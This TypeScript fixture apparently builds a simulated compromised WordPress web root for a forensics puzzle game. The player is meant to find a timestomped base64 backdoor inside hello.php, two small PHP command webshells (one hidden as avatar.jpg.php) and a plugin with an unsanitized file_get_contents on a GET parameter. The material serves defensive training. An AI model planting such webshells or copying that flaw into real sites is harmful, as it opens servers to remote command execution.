/**
 * The web root as the intruder left it (plot Phases C and E, steps 9 to 18): the WordPress files, the vulnerable
 * plugin, the backdoor in `hello.php`, and the two webshells. Everything the player finds is here, with the times
 * that make each find work:
 *
 *  - WordPress core files are dated 2021.
 *  - `hello.php` (the backdoor) was timestomped to a core file's exact time: `find -mtime` skips it, `ls -la`
 *    shows a believable date, and only its size and the base64 blob give it away (step 11).
 *  - `tmp_up.php` (the first webshell) has its true time, inside the attack window, so `find -mtime` catches it (17).
 *  - `avatar.jpg.php` (the second) was timestomped too, and hides behind a double extension (17).
 *  - A few honest files contain the words `base64_decode(` and `system(`, so `grep -rnE` finds noise as well (17).
 *
 * Paths are POSIX (`/var/www/html/...`). Times are epoch ms. File contents are placeholders for the author to edit.
 */
import { at } from '../../../apps/story/time.js';
import { PHASE_NAMES } from '../stage2/story';

export const WEB_ROOT = '/var/www/html';
const P = (rest: string) => `${WEB_ROOT}/${rest}`;
export const PLUGIN_DIR = P(`wp-content/plugins/${PHASE_NAMES.vulnerablePlugin}`);
export const PLUGIN_FILE = `${PLUGIN_DIR}/jsmol.php`;
export const BACKDOOR = P('wp-content/plugins/hello.php');
export const WEBSHELL_RECENT = P('wp-content/uploads/2003/11/tmp_up.php');
export const WEBSHELL_STOMPED = P('wp-content/uploads/2003/11/avatar.jpg.php');
export const GALLERY_TEMPLATE = P('wp-content/themes/twentytwenty/templates/template-gallery.php');
/** The core file whose time the backdoor copies, and the one the second webshell copies. */
export const STOMP_FROM = P('wp-includes/version.php');
export const STOMP_FROM_2 = P('wp-load.php');

/** Core files are dated 2021: the era the plot gives the real WordPress files. */
const CORE_TIME = at('2021-03-18 09:12:44');
const CORE_TIME_2 = at('2021-03-18 09:12:51');
const PLUGIN_TIME = at('2021-03-18 09:13:02');

const b64 = (text: string) => btoa(text);

/** The blob the backdoor evaluates: a request-driven command runner, padded with filler so the file is oversized. */
function backdoorBlob(): string {
  const payload = "if(isset($_REQUEST['cmd'])){ @system($_REQUEST['cmd']); die(); }";
  const filler = Array.from({ length: 36 }, (_, i) => `/*${(i * 2654435761 >>> 0).toString(36)}*/`).join('');
  return b64(`${payload}${filler}`);
}

const HELLO_DOLLY_HEAD = `<?php
/**
 * @package Hello_Dolly
 * Plugin Name: Hello Dolly
 * Description: This is not just a plugin, it symbolizes the hope and enthusiasm of an entire generation.
 * Version: 1.7.2
 */
function hello_dolly_get_lyric() {
\t$lyrics = "Hello, Dolly\\nWell, hello, Dolly\\nIt's so nice to have you back where you belong";
\t$lyrics = explode( "\\n", $lyrics );
\treturn wptexturize( $lyrics[ mt_rand( 0, count( $lyrics ) - 1 ) ] );
}
function hello_dolly() { echo '<p id="dolly">' . hello_dolly_get_lyric() . '</p>'; }
add_action( 'admin_notices', 'hello_dolly' );
`;

const SHORTCODE_CALL = "<?php echo do_shortcode('[jsmol id=\"mol-3\"]'); ?>";

/** The gallery page template. It calls the plugin's shortcode (plot step 13 removes the call). */
export const GALLERY_TEMPLATE_BODY = `<?php
/* Template Name: Gallery */
get_header();
?>
<h1>Gallery</h1>
${SHORTCODE_CALL}
<?php get_footer(); ?>
`;

export interface WebrootFixture {
  readonly files: Readonly<Record<string, string>>;
  readonly times: Readonly<Record<string, number>>;
}

export function webrootFixture(): WebrootFixture {
  const files: Record<string, string> = {};
  const times: Record<string, number> = {};
  const add = (path: string, content: string, time: number) => {
    files[path] = content;
    times[path] = time;
  };

  // WordPress core.
  add(P('index.php'), '<?php\ndefine( \'WP_USE_THEMES\', true );\nrequire __DIR__ . \'/wp-blog-header.php\';\n', CORE_TIME);
  add(P('wp-blog-header.php'), '<?php\nif ( ! isset( $wp_did_header ) ) {\n\t$wp_did_header = true;\n\trequire_once __DIR__ . \'/wp-load.php\';\n\twp();\n\trequire_once ABSPATH . WPINC . \'/template-loader.php\';\n}\n', CORE_TIME);
  add(STOMP_FROM_2, '<?php\ndefine( \'ABSPATH\', __DIR__ . \'/\' );\nrequire_once ABSPATH . \'wp-config.php\';\nrequire_once ABSPATH . \'wp-settings.php\';\n', CORE_TIME_2);
  add(P('wp-login.php'), '<?php\nrequire __DIR__ . \'/wp-load.php\';\n// wp-login: the login form and the password reset flow\n', CORE_TIME);
  add(P('wp-settings.php'), '<?php\n// Settings: loads the rest of WordPress\ndefine( \'WPINC\', \'wp-includes\' );\n', CORE_TIME);
  add(STOMP_FROM, "<?php\n$wp_version = '5.7';\n$wp_db_version = 49752;\n$required_php_version = '5.6.20';\n$required_mysql_version = '5.0';\n", CORE_TIME);
  add(P('wp-includes/pluggable.php'), '<?php\n// pluggable functions: wp_mail, wp_set_auth_cookie, wp_hash_password\nfunction wp_hash_password( $password ) { global $wp_hasher; return $wp_hasher->HashPassword( trim( $password ) ); }\n', CORE_TIME);
  // Honest hits for `grep -rnE "eval\\(|base64_decode\\(|system\\(|passthru\\("`: the player must tell them from the real ones.
  add(P('wp-includes/ID3/getid3.lib.php'), "<?php\n// getID3 library\nclass getid3_lib {\n\tpublic static function decodeEmbedded($raw) { return base64_decode($raw); }\n}\n", CORE_TIME);
  add(P('wp-content/themes/twentytwenty/inc/template-tags.php'), "<?php\n// Template tags. Nothing here calls system() or touches the file system.\nfunction twentytwenty_site_logo() { echo get_custom_logo(); }\n", CORE_TIME);
  add(P('wp-content/themes/twentytwenty/style.css'), '/*\nTheme Name: Twenty Twenty\nVersion: 1.7\n*/\nbody { font-family: sans-serif; }\n', CORE_TIME);
  add(P('wp-content/themes/twentytwenty/functions.php'), '<?php\nfunction twentytwenty_theme_support() { add_theme_support( \'title-tag\' ); }\nadd_action( \'after_setup_theme\', \'twentytwenty_theme_support\' );\n', CORE_TIME);
  add(GALLERY_TEMPLATE, GALLERY_TEMPLATE_BODY, at('2003-09-02 16:20:00'));
  add(P('wp-content/plugins/akismet/akismet.php'), '<?php\n/*\nPlugin Name: Akismet Anti-Spam\nVersion: 4.1.9\n*/\nclass Akismet { public static function init() {} }\n', PLUGIN_TIME);
  add(P('wp-content/plugins/index.php'), '<?php\n// Silence is golden.\n', PLUGIN_TIME);

  // The site's own config: edited by the admin, not part of the 2021 core.
  add(
    P('wp-config.php'),
    `<?php
define( 'DB_NAME', '${PHASE_NAMES.dbName}' );
define( 'DB_USER', '${PHASE_NAMES.dbSiteUser}' );
define( 'DB_PASSWORD', 'ws01-wp-2003' );
define( 'DB_HOST', 'localhost' );
define( 'AUTH_KEY',         'k1-put-your-unique-phrase-here' );
define( 'SECURE_AUTH_KEY',  'k2-put-your-unique-phrase-here' );
define( 'LOGGED_IN_KEY',    'k3-put-your-unique-phrase-here' );
define( 'NONCE_KEY',        'k4-put-your-unique-phrase-here' );
define( 'AUTH_SALT',        'k5-put-your-unique-phrase-here' );
define( 'SECURE_AUTH_SALT', 'k6-put-your-unique-phrase-here' );
define( 'LOGGED_IN_SALT',   'k7-put-your-unique-phrase-here' );
define( 'NONCE_SALT',       'k8-put-your-unique-phrase-here' );
$table_prefix = 'wp_';
`,
    at('2003-08-14 10:05:00'),
  );

  // The vulnerable plugin (step 9).
  add(
    PLUGIN_FILE,
    `<?php
/*
Plugin Name: JSmol2WP
Description: Embed JSmol molecule viewers in posts and pages.
Version: 1.07
*/
function jsmol_viewer( $atts ) {
\t$query = $_GET['query'];
\t$data  = file_get_contents( $query );   // the molecule file to load
\treturn '<div class="jsmol" data-model="' . esc_attr( $data ) . '"></div>';
}
add_shortcode( 'jsmol', 'jsmol_viewer' );
`,
    PLUGIN_TIME,
  );
  add(`${PLUGIN_DIR}/readme.txt`, '=== JSmol2WP ===\nStable tag: 1.07\n', PLUGIN_TIME);

  // The backdoor (steps 11 and 12): the plugin file Hello Dolly, rewritten, dated like version.php.
  add(BACKDOOR, `${HELLO_DOLLY_HEAD}eval( base64_decode( '${backdoorBlob()}' ) );\n`, CORE_TIME);

  // The webshells (step 17).
  add(P('wp-content/uploads/2003/11/header_photo.jpg'), 'JPEG placeholder: the uploaded header photo\n', at('2003-11-03 11:40:00'));
  add(WEBSHELL_RECENT, "<?php @system($_GET['cmd']); ?>\n", at('2003-11-21 02:31:07'));
  add(WEBSHELL_STOMPED, "<?php // avatar\nif (isset($_REQUEST['c'])) { eval(base64_decode($_REQUEST['c'])); }\n?>\n", CORE_TIME_2);

  return { files, times };
}

/** Every path the fixture writes, for a checkpoint's `removed` list. */
export const webrootPaths = (): string[] => Object.keys(webrootFixture().files);
